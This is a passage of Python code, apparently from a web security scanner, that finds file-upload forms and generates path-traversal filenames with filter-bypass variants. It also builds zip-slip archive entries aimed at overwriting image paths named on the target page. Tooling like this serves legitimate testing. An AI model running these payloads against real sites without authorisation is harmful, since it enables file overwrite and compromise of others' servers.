            def attr(key, raw=raw):
                m = re.search(key + r"\s*=\s*[\"']([^\"']*)[\"']", raw,
                              re.IGNORECASE)
                return m.group(1) if m else ""

            if attr("name"):
                fields.append({"name": attr("name"),
                               "type": (attr("type") or "text").lower(),
                               "id": attr("id"),
                               "value": attr("value")})
        if not any(f["type"] == "file" for f in fields):
            continue
        action_m = re.search(r"action\s*=\s*[\"']([^\"']*)[\"']", attrs,
                             re.IGNORECASE)
        forms.append({
            "action": urljoin(page_url,
                              action_m.group(1)) if action_m
            else page_url,
            "fields": fields})
    return forms[:6]


def traversal_name_variants(canary: str) -> list:
    """Upload name traversal variants (plain, then filter-bypass)."""
    return [f"../{canary}", f"....//{canary}", f"..././{canary}",
            f"..;/{canary}", f"..%2f{canary}", f"..\\{canary}"]


def zip_slip_entries(page_body: str, canary: str) -> list:
    """Archive entry names traversing to page-mentioned image paths."""
    paths: Dict[str, None] = {}
    for path in re.findall(
            r"(/[\w.-]+(?:/[\w.-]+)+\.(?:jpe?g|png|gif))",
            page_text(page_body)):
        path = re.sub(r"^(?:/\.\.)+", "", path)
        paths.setdefault(path, None)
    ranked = sorted(paths, key=lambda p: -p.count("/"))
    entries = ["../" * 8 + path.lstrip("/") for path in ranked[:2]]
    entries.append(f"../{canary}")
    return entries[:3]


def zip_bytes(entry_name: str, content: bytes) -> bytes:
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as archive:
        archive.writestr(entry_name, content)
    return buf.getvalue()
